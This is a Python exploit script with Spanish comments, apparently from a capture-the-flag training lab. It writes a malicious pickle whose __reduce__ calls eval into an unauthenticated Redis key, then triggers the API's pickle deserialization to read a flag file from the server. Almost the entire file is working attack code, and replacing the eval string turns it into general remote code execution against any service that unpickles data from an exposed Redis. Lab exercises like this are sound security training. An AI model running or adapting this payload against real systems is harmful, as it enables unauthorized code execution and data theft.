#!/usr/bin/env python3
"""Caza de F1 desde la posición del atacante (host del lab).

Explota A-02 (pickle.loads sobre datos de Redis) + A-07 (Redis expuesto sin
AUTH, bind 0.0.0.0): escribe un pickle malicioso en la clave prefs:<correo>
y pide la preferencia a la API; el eval del payload lee /opt/aurora/flag1.txt.
Material DE LABORATORIO (aurora-lab-vuln), localhost: nunca contra producción.
"""
import pickle
import socket
import sys
import urllib.request

REDIS_HOST, REDIS_PORT = "127.0.0.1", 6379   # pf vulnredis -> VM lab :6379
API_BASE = "http://127.0.0.1:5001"           # pf vulnweb   -> VM lab :5000
CORREO = "caza@flag.local"


class Bomba(object):
    """Objeto cuyo pickle ejecuta código al deserializarlo (patrón A-02)."""

    def __reduce__(self):
        return (eval, ("open('/opt/aurora/flag1.txt').read()",))


def redis_set(clave: str, valor: bytes) -> str:
    con = socket.create_connection((REDIS_HOST, REDIS_PORT), timeout=5)
    try:
        partes = [b"SET", clave.encode(), valor]
        msg = b"".join(b"$" + str(len(p)).encode() + b"\r\n" + p + b"\r\n" for p in partes)
        con.sendall(b"*" + str(len(partes)).encode() + b"\r\n" + msg)
        return con.recv(64).decode(errors="replace").strip()
    finally:
        con.close()


def api_get(correo: str) -> str:
    with urllib.request.urlopen(f"{API_BASE}/api/preferencias/{correo}", timeout=10) as r:
        return r.read().decode(errors="replace")


print("[*] SET prefs:%s = pickle(%d bytes) via Redis %s:%d -> %s" % (
    CORREO, len(carga := pickle.dumps(Bomba())), REDIS_HOST, REDIS_PORT,
    redis_set("prefs:" + CORREO, carga)))
print("[*] GET %s/api/preferences/%s" % (API_BASE, CORREO))
cuerpo = api_get(CORREO)
print("[*] respuesta: %s" % cuerpo[:400])
if "FLAG{" in cuerpo:
    print("[+] F1 CAZADA: %s" % [z for z in cuerpo.split('"') if "FLAG{" in z][0])
    sys.exit(0)
print("[-] sin flag en la respuesta")
sys.exit(1)
